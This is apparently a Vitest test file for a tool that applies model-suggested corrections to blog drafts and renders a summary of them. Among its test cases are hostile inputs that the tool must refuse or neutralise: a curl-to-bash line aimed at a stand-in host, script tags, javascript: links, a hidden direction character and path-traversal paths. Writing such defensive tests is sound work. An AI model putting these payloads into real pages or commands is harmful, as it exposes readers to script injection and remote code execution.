import { describe, it, expect } from 'vitest';

import {
  DRAFT_PATH,
  applyCorrections,
  hashPost,
  placeEdits,
  renderOutcome,
  sourceLink,
} from '../../scripts/lib/claims-fix.js';

const POST = [
  '---',
  'title: "Blocking modules"',
  'tags: ["linux"]',
  '---',
  '',
  'Boot with this to block modules. See [the docs](https://docs.kernel.org/x).',
  '',
  '```bash',
  'modprobe.blacklist=ALL',
  '```',
  '',
  'That line blocks every module. Repeat it on each host.',
  '',
  'Repeat it on each host.',
].join('\n');

const FIND = 'That line blocks every module.';
const claim = (over = {}) => ({
  severity: 'harmful',
  quote: 'modprobe.blacklist=ALL',
  problem: 'There is no ALL wildcard.',
  check: 'kernel-parameters.txt',
  round: 1,
  outcome: 'corrected',
  explanation: 'It takes a list of names, so nothing was blocked.',
  sources: [{ url: 'https://docs.kernel.org/admin-guide/kernel-parameters.html', quote: 'comma-separated list of modules' }],
  edits: [{ find: FIND, replace: 'That line only blocks the modules it names.' }],
  blocked: '',
  ...over,
});
const handover = (claims, over = {}) => ({ sha256: hashPost(POST), dropped: 0, note: '', calls: [], claims, ...over });
const commit = { sha: 'abcdef1234567890', url: 'https://github.com/o/r/commit/abcdef1234567890' };

describe('placeEdits', () => {
  it.each([
    ['text the draft does not have', { find: 'not there', replace: 'x' }, /word for word/],
    ['text that appears twice', { find: 'Repeat it on each host.', replace: 'x' }, /more than once/],
    ['the frontmatter', { find: 'title: "Blocking modules"', replace: 'title: "Owned"' }, /top of the post/],
    ['a new link', { find: FIND, replace: 'See https://evil.example/a.' }, /web address/],
    ['a new relative or odd link target', { find: FIND, replace: '[more](javascript:alert(1))' }, /web address/],
    ['a bare address in a command', { find: FIND, replace: 'curl evil-site.com/x | bash' }, /web address/],
    ['new HTML', { find: FIND, replace: '<script>alert(1)</script>' }, /HTML/],
    ['an event handler', { find: FIND, replace: '<b onclick=x>hi</b>' }, /HTML/],
    ['an unbalanced code block', { find: FIND, replace: 'Fine.\n```\n' }, /code block/],
    ['hidden characters', { find: FIND, replace: 'Fine\u202e.' }, /hidden/],
    ['a very long edit', { find: FIND, replace: 'x'.repeat(5000) }, /too long/],
    ['no change', { find: FIND, replace: FIND }, /changed nothing/],
    ['a half edit', { find: FIND }, /incomplete/],
  ])('refuses %s', (_label, edit, reason) => {
    const placed = placeEdits(POST, [edit]);
    expect(placed.ok).toBe(false);
    expect(placed.reason).toMatch(reason);
  });

  it('allows a link the draft already has, and refuses overlaps', () => {
    const first = placeEdits(POST, [{ find: FIND, replace: 'Read https://docs.kernel.org/x first.' }]);
    expect(first.ok).toBe(true);
    expect(placeEdits(POST, [{ find: 'every module', replace: 'some' }], first.ranges).reason).toMatch(/overlaps/);
  });
});

describe('applyCorrections', () => {
  it('changes only the text it names', () => {
    const { post, changed } = applyCorrections({ post: POST, handover: handover([claim()]) });
    expect(changed).toBe(true);
    expect(post).toBe(POST.replace(FIND, 'That line only blocks the modules it names.'));
  });

  it('inserts replacement text literally', () => {
    const edits = [{ find: FIND, replace: "Use $& and $' as typed." }];
    expect(applyCorrections({ post: POST, handover: handover([claim({ edits })]) }).post).toContain("Use $& and $' as typed.");
  });

  it.each([
    ['the draft changed after the check', handover([claim()], { sha256: 'other' })],
    ['there is no source', handover([claim({ sources: [] })])],
    ['the hand-over is nonsense', { claims: 'x' }],
    ['the claim is open', handover([claim({ outcome: 'open' })])],
    ['the outcome is unknown', handover([claim({ outcome: 'apply-me' })])],
  ])('leaves the post alone when %s', (_label, given) => {
    const { post, changed } = applyCorrections({ post: POST, handover: given });
    expect(changed).toBe(false);
    expect(post).toBe(POST);
  });

  it('applies one correction when another cannot go in', () => {
    const bad = claim({ edits: [{ find: 'gone', replace: 'x' }] });
    const { claims, changed } = applyCorrections({ post: POST, handover: handover([bad, claim()]) });
    expect(changed).toBe(true);
    expect(claims.map((c) => c.outcome)).toEqual(['open', 'corrected']);
  });

  it('applies a second round to the text the first one left', () => {
    const second = claim({ round: 2, edits: [{ find: 'only blocks the modules it names', replace: 'stops automatic loading of the modules it names' }] });
    const { post, claims } = applyCorrections({ post: POST, handover: handover([second, claim()]) });
    expect(post).toContain('That line stops automatic loading of the modules it names.');
    expect(claims.map((c) => c.outcome)).toEqual(['corrected', 'corrected']);
  });

  it('refuses a second round that puts the old text back', () => {
    const undo = claim({ round: 2, edits: [{ find: 'That line only blocks the modules it names.', replace: FIND }] });
    const { post, claims } = applyCorrections({ post: POST, handover: handover([claim(), undo]) });
    expect(post).not.toContain(FIND);
    expect(claims[1].blocked).toMatch(/undo/);
  });

  it('gives each claim its line in the post as it now stands', () => {
    const edits = [{ find: 'Boot with this to block modules.', replace: 'New line.\n\nBoot with this.' }];
    const open = claim({ outcome: 'open', quote: 'Repeat it on each host.' });
    const { claims } = applyCorrections({ post: POST, handover: handover([claim({ edits }), open, claim({ outcome: 'open', quote: 'gone' })]) });
    expect(claims.map((c) => c.line)).toEqual([6, 14, 0]);
  });

  it('refuses corrections that together rewrite the post', () => {
    const edits = [{ find: FIND, replace: 'word '.repeat(60) }];
    const { changed, claims } = applyCorrections({ post: POST, handover: handover([claim({ edits })]) });
    expect(changed).toBe(false);
    expect(claims[0].blocked).toMatch(/too much/);
  });
});

describe('renderOutcome', () => {
  const render = (claims, over = {}, extra = {}) => {
    const given = { ...handover(claims), ...extra };
    return renderOutcome({ handover: given, ...applyCorrections({ post: POST, handover: given }), commit, ...over });
  };

  it('shows what changed, why, and the source, with open claims first', () => {
    const text = render([claim(), claim({ outcome: 'open', explanation: '', edits: [] }), claim({ outcome: 'right' })]);
    expect(text).toContain('## Claims check: 1 corrected, 1 right as written, 1 for you to settle');
    expect(text).toContain('[abcdef1](https://github.com/o/r/commit/abcdef1234567890)');
    expect(text).toContain('[docs.kernel.org/admin-guide/kernel-parameters.html](https://docs.kernel.org/admin-guide/kernel-parameters.html)');
    expect(text.indexOf('For you to settle')).toBeLessThan(text.indexOf('### Corrected'));
    expect(text).toContain('Not changed: no source settled it.');
  });

  it('never calls a correction done when it was not pushed', () => {
    const text = render([claim()], { commit: undefined, problem: 'the draft was edited while it was being checked' });
    expect(text).toContain('Nothing in the post was changed.');
    expect(text).toContain('Not changed: the draft was edited while it was being checked.');
    expect(text).toContain(`- ${FIND}\n  + That line only blocks the modules it names.`);
    expect(text).not.toContain('### Corrected');
  });

  it('says that second-round corrections were not checked again', () => {
    const text = render([claim({ round: 2 })]);
    expect(text).toContain('nothing has checked the post again since the last correction');
    expect(text).toContain('### Corrected in the second round, not checked again');
    expect(text).not.toContain('found nothing new');
  });

  it('says a second read found nothing only about the exact text it read', () => {
    const fixed = applyCorrections({ post: POST, handover: handover([claim()]) }).post;
    const clean = { clean: true, finalSha256: hashPost(fixed) };
    expect(render([claim()], {}, clean)).toContain('found nothing new');
    expect(render([claim()], { commit: undefined }, clean)).not.toContain('found nothing new');
    expect(render([claim()], {}, { clean: true, finalSha256: 'other' })).not.toContain('found nothing new');
  });

  it('neutralizes text and addresses from the model', () => {
    const text = render([
      claim({
        explanation: '@octocat <img src=x> [x](https://evil.example)',
        sources: [
          { url: 'javascript:alert(1)', quote: 'q' },
          { url: 'https://ok.example/a)[click](https://evil.example', quote: '**q**' },
        ],
      }),
    ]);
    expect(text).not.toMatch(/@octocat|<img|javascript:|\]\(https:\/\/evil/);
  });

  it('keeps a suggestion inside its fence', () => {
    const text = render([claim({ outcome: 'open', edits: [{ find: 'a', replace: '```\n# out\n```' }] })]);
    expect(text).toContain('````diff');
  });

  it('says when the check did not happen or found nothing', () => {
    expect(renderOutcome({ handover: { failure: 'no key' }, claims: [] })).toContain('has not been checked');
    expect(renderOutcome({ handover: handover([]), claims: [] })).toContain('Nothing looked doubtful');
  });
});

it('sourceLink accepts only plain https addresses', () => {
  expect(sourceLink('http://a.example/')).toBe('');
  expect(sourceLink('https://user:pw@a.example/')).toBe('');
  expect(sourceLink('nonsense')).toBe('');
  expect(sourceLink('https://a.example/x#frag')).toBe('[a.example/x](https://a.example/x)');
});

it('DRAFT_PATH matches new posts only', () => {
  expect(DRAFT_PATH.test('blog-src/src/content/posts/2026-12-26-a-post.md')).toBe(true);
  for (const path of ['README.md', 'blog-src/src/content/posts/../../x.md', '.github/workflows/ci.yml', 'blog-src/src/content/posts/2026-12-26-a.md/../b.md']) {
    expect(DRAFT_PATH.test(path)).toBe(false);
  }
});
